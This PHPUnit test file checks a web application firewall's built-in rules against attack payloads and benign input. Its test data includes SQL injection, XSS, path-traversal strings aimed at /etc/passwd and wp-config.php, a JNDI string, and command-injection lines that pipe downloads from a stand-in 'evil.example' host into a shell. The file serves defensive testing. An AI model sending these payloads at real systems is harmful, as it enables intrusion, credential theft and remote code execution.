<?php
/**
 * Firewall rule tests.
 *
 * @package TowerHound
 */

use PHPUnit\Framework\TestCase;
use TowerHound\Firewall\Inspection;
use TowerHound\Firewall\Rules;

/**
 * Attack payloads must match; ordinary input must not.
 */
final class FirewallRulesTest extends TestCase {

	/**
	 * First match of the built-in rules in a request.
	 *
	 * @param array $request Parts of the request, see Inspection::run().
	 * @return array|null
	 */
	private function match( array $request ) {
		$matches = ( new Inspection( Rules::built_in() ) )->run( $request + array( 'agent' => '', 'path' => '/', 'query' => array(), 'body' => array(), 'json' => array() ) );
		return $matches ? $matches[0] : null;
	}

	/**
	 * Attack payloads with the category they belong to.
	 *
	 * @return array
	 */
	public function attacks() {
		return array(
			array( "1' UNION SELECT user_pass FROM wp_users-- -", 'sqli' ),
			array( '1 UNION/**/ALL/**/SELECT 1,2,3', 'sqli' ),
			array( "1' or '1'='1", 'sqli' ),
			array( 'x" OR "a"="a', 'sqli' ),
			array( '1 or 1=1--', 'sqli' ),
			array( '1 AND SLEEP(5)', 'sqli' ),
			array( '1; DROP TABLE wp_users', 'sqli' ),
			array( "1 AND extractvalue(1,concat(0x7e,version()))", 'sqli' ),
			array( 'SELECT table_name FROM information_schema.tables', 'sqli' ),
			array( '<script>alert(1)</script>', 'xss' ),
			array( '%3Cscript%3Ealert(1)%3C/script%3E', 'xss' ),
			array( '%253Cscript%253E', 'xss' ),
			array( '<img src=x onerror=alert(1)>', 'xss' ),
			array( '<svg/onload=alert(1)>', 'xss' ),
			array( 'javascript:alert(document.domain)', 'xss' ),
			array( '<iframe src="https://evil.example">', 'xss' ),
			array( '../../../../etc/passwd', 'lfi' ),
			array( '..\\..\\windows\\win.ini', 'lfi' ),
			array( '../wp-config.php', 'lfi' ),
			array( 'php://filter/convert.base64-encode/resource=index.php', 'lfi' ),
			array( '/proc/self/environ', 'lfi' ),
			array( '/etc//passwd', 'lfi' ),
			array( '/etc/./passwd', 'lfi' ),
			array( '/etc/.//./passwd', 'lfi' ),
			array( '/proc//self/environ', 'lfi' ),
			array( '..//..//config', 'lfi' ),
			array( 'x/../../wp-content/../wp-config.php', 'lfi' ),
			array( "x') || ( 'a' like 'a", 'sqli' ),
			array( '<a href="x" title=\'y\' onclick = "z">', 'xss' ),
			array( 'a/*b*/<script/*c*/>', 'xss' ),
			array( '<?php system("id"); ?>', 'rce' ),
			array( ';wget http://evil.example/x.sh', 'rce' ),
			array( '$(curl http://evil.example)', 'rce' ),
			array( ';curl evil.example|sh', 'rce' ),
			array( ';curl evil.example;', 'rce' ),
			array( '\';curl evil.example\'', 'rce' ),
			array( '";curl evil.example"', 'rce' ),
			array( '|curl evil.example|bash', 'rce' ),
			array( ';wget evil.example&&x', 'rce' ),
			array( ';curl evil.example&', 'rce' ),
			array( '`curl evil.example`', 'rce' ),
			array( '$x;nc evil.example>x', 'rce' ),
			array( '\';id;\'', 'rce' ),
			array( '";id;"', 'rce' ),
			array( ';id;#', 'rce' ),
			array( 'x\';id;\'', 'rce' ),
			array( 'O:8:"stdClass":0:{}', 'rce' ),
			array( '${jndi:ldap://evil.example/a}', 'rce' ),
		);
	}

	/**
	 * Input that ordinary visitors send.
	 *
	 * @return array
	 */
	public function benign() {
		return array(
			array( 'hello world' ),
			array( "don't stop me now" ),
			array( 'rock & roll; or 2 = 3' ),
			array( "it's 1=1 math" ),
			array( 'one or two = three' ),
			array( 'Great post! I would say it is 50/50 -- really. Email me: jane@example.com #thanks' ),
			array( 'The European Union selected a new committee.' ),
			array( 'Select your size from the dropdown; update your cart.' ),
			array( 'a/b/c.html' ),
			array( 'https://example.com/page?ref=newsletter&utm_source=mail' ),
			array( 'Price: $10 (incl. tax), 20% off' ),
			array( 'C:\\Users\\Public\\file.txt' ),
			array( 'I love JavaScript: it is great' ),
			array( 'Use <strong>bold</strong> and <em>italic</em> text' ),
			array( '{"title":"Hello","content":"World"}' ),
			array( 'Café menu — crème brûlée, naïve résumé' ),
			array( 'user@example.com' ),
			array( '12345' ),
			array( 'Click on "Save" to continue' ),
			array( 'Skills: Java; Python; Perl' ),
			array( 'Tools: git; curl; wget; bash.' ),
			array( 'name;id;email' ),
			array( '"name";"id";"price"' ),
			array( 'See; curl example, wget.' ),
		);
	}

	/**
	 * @dataProvider attacks
	 *
	 * @param string $payload  Payload.
	 * @param string $category Expected category.
	 */
	public function test_attack_is_matched( $payload, $category ) {
		$hit = $this->match( array( 'body' => array( 'q' => $payload ) ) );
		$this->assertNotNull( $hit, $payload );
		$this->assertSame( $category, $hit['category'], $payload );
	}

	/**
	 * @dataProvider benign
	 *
	 * @param string $value Ordinary input.
	 */
	public function test_benign_input_passes( $value ) {
		$this->assertNull( $this->match( array( 'body' => array( 'q' => $value ) ) ), $value );
	}

	public function test_attack_tool_user_agent() {
		$this->assertNotNull( $this->match( array( 'agent' => 'sqlmap/1.7.2#stable (https://sqlmap.org)' ) ) );
		$this->assertNull( $this->match( array( 'agent' => 'Mozilla/5.0 (Windows NT 10.0; Win64; x64) AppleWebKit/537.36 (KHTML, like Gecko) Chrome/120.0 Safari/537.36' ) ) );
	}

	public function test_sensitive_file_probe() {
		$this->assertNotNull( $this->match( array( 'path' => '/.env' ) ) );
		$this->assertNotNull( $this->match( array( 'path' => '/wp-config.php.bak' ) ) );
		$this->assertNotNull( $this->match( array( 'path' => '/.git/config' ) ) );
		$this->assertNull( $this->match( array( 'path' => '/blog/2026/12/hello-world/' ) ) );
		$this->assertNull( $this->match( array( 'path' => '/wp-json/wp/v2/posts' ) ) );
	}

	/**
	 * Every pattern on 64 KB that are made to keep it busy.
	 */
	public function test_no_pattern_takes_long() {
		$size   = 65536;
		$starts = array(
			"'or", "'or ", "' ", 'or 1=', 'or 1', 'union ', 'union all ', 'sleep(1', 'benchmark(1', 'concat(', 'updatexml ', 'into ', '; ', ';insert into a ', ';update a set b ', '< ', '<a ',
			'<a onload ', '<a onload', 'javascript:a ', 'javascript:', '../', '../a', '/etc', '/etc/', '..//', '/./', 'etc/./', '` ', '$(', 'O:1:"a', '/*', '/* ', 'document ', 'eval( ', '${ ',
			'/wp-config.php', '/.env.a', 'data:', "\0", '%25',
		);
		$rules  = Rules::built_in();
		$took   = array();
		foreach ( $starts as $start ) {
			foreach ( array( $start, $start . str_repeat( ' ', 300 ), $start . str_repeat( 'a', 300 ), $start . str_repeat( ' ', $size ), $start . str_repeat( 'a', $size ), $start . str_repeat( '1', $size ) ) as $unit ) {
				$text = substr( str_repeat( $unit, (int) ceil( $size / strlen( $unit ) ) ), 0, $size );
				foreach ( array( '', "='", '(' ) as $end ) {
					foreach ( $rules as $rule ) {
						$milliseconds = $this->time( $text . $end, $rule );
						if ( $milliseconds > 100 ) {
							$took[] = $rule['id'] . ' on ' . substr( $unit, 0, 20 ) . $end . ': ' . $milliseconds;
						}
					}
				}
			}
		}
		$this->assertSame( array(), $took );
	}

	/**
	 * Shortest of up to three attempts, because the computer may be busy with something else.
	 *
	 * @param string $text Text.
	 * @param array  $rule Rule.
	 * @return float Milliseconds.
	 */
	private function time( $text, array $rule ) {
		$best = INF;
		for ( $i = 0; $i < 3 && $best > 100; $i++ ) {
			$began = microtime( true );
			foreach ( Rules::texts( $text ) as $form ) {
				$this->assertNotFalse( Rules::find( $rule['conditions'][0]['pattern'], $form ), $rule['id'] );
			}
			$best = min( $best, 1000 * ( microtime( true ) - $began ) );
		}
		return $best;
	}

	/** Settings of PHP for patterns: the compiler of PCRE and the number of steps. */
	public function limits() {
		return array(
			'default'            => array( '1', '1000000' ),
			'without a compiler' => array( '0', '1000000' ),
			'low limit'          => array( '0', '1000' ),
			'high limit'         => array( '1', '100000000' ),
		);
	}

	/**
	 * @dataProvider limits
	 */
	public function test_an_event_handler_cannot_hide_behind_padding( $jit, $steps ) {
		$old = array( ini_get( 'pcre.jit' ), ini_get( 'pcre.backtrack_limit' ) );
		ini_set( 'pcre.jit', $jit );
		ini_set( 'pcre.backtrack_limit', $steps );
		try {
			foreach ( array( 'x ', '<a', ' on', ' onload ', '"onload', ' onpageshow ', "' " ) as $unit ) {
				// Almost the 2 MB that are looked at.
				$text = '<a ' . substr( str_repeat( $unit, 1048576 ), 0, Inspection::MAX_BYTES - 100 );
				$hit  = $this->match( array( 'body' => array( 'q' => $text . '><img src=x onerror=alert(1)>' ) ) );
				$this->assertSame( 'xss.event_handler', $hit['id'], $unit );
				$this->assertNull( $this->match( array( 'body' => array( 'q' => $text . '>' ) ) ), $unit );
				$this->assertSame( $steps, ini_get( 'pcre.backtrack_limit' ) );
			}
		} finally {
			ini_set( 'pcre.jit', $old[0] );
			ini_set( 'pcre.backtrack_limit', $old[1] );
		}
	}

	public function test_a_pattern_that_gives_up_has_not_found_nothing() {
		$old = (string) ini_get( 'pcre.backtrack_limit' );
		ini_set( 'pcre.backtrack_limit', '10' );
		try {
			$this->assertFalse( Rules::find( '/(*NO_JIT)(?:a|b|ab)*c$/', str_repeat( 'ab', 1000 ) . 'c.' ) );
		} finally {
			ini_set( 'pcre.backtrack_limit', $old );
		}
	}
}
